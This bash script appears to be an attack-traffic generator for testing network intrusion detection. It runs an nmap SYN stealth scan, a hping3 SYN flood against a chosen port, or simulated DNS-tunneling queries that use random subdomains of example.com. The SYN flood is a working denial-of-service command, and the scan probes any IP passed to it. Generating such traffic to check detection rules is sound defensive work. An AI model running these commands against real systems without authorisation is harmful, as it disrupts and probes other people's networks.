#!/bin/bash
# Traffic Generation Script for Network Defense Toolkit
# Supports: Port Scan, SYN Flood, DNS Tunneling

show_usage() {
  echo "Usage: $0 <attack> <target_ip> [port/dns_server]"
  echo ""
  echo "Attacks:"
  echo "  portscan        Run an Nmap SYN stealth scan"
  echo "  synflood        Launch SYN flood with hping3"
  echo "  dnstunnel       Simulate DNS tunneling queries"
  echo ""
  echo "Examples:"
  echo "  $0 portscan 192.168.1.10"
  echo "  $0 synflood 192.168.1.10 80"
  echo "  $0 dnstunnel 192.168.1.1"
  exit 1
}

if [ $# -lt 2 ]; then
  show_usage
fi

ATTACK=$1
TARGET=$2
OPTIONAL=$3

case $ATTACK in
  portscan)
    echo "[*] Running SYN stealth port scan against $TARGET ..."
    nmap -sS -T4 -Pn $TARGET -oN portscan_results.txt
    echo "[+] Port scan complete. Results saved in portscan_results.txt"
    ;;

  synflood)
    if [ -z "$OPTIONAL" ]; then
      echo "Error: Missing port for SYN flood."
      show_usage
    fi
    echo "[*] Launching SYN flood against $TARGET on port $OPTIONAL ..."
    sudo hping3 -S --flood -V -p $OPTIONAL $TARGET
    ;;

  dnstunnel)
    echo "[*] Simulating DNS tunneling queries against $TARGET ..."
    for i in {1..10}; do
      PAYLOAD=$(head /dev/urandom | tr -dc A-Za-z0-9 | head -c 16)
      dig $PAYLOAD.example.com @$TARGET
    done
    echo "[+] DNS tunneling simulation complete. Check Suricata logs for alerts."
    ;;

  *)
    echo "Error: Unknown attack type '$ATTACK'"
    show_usage
    ;;
esac
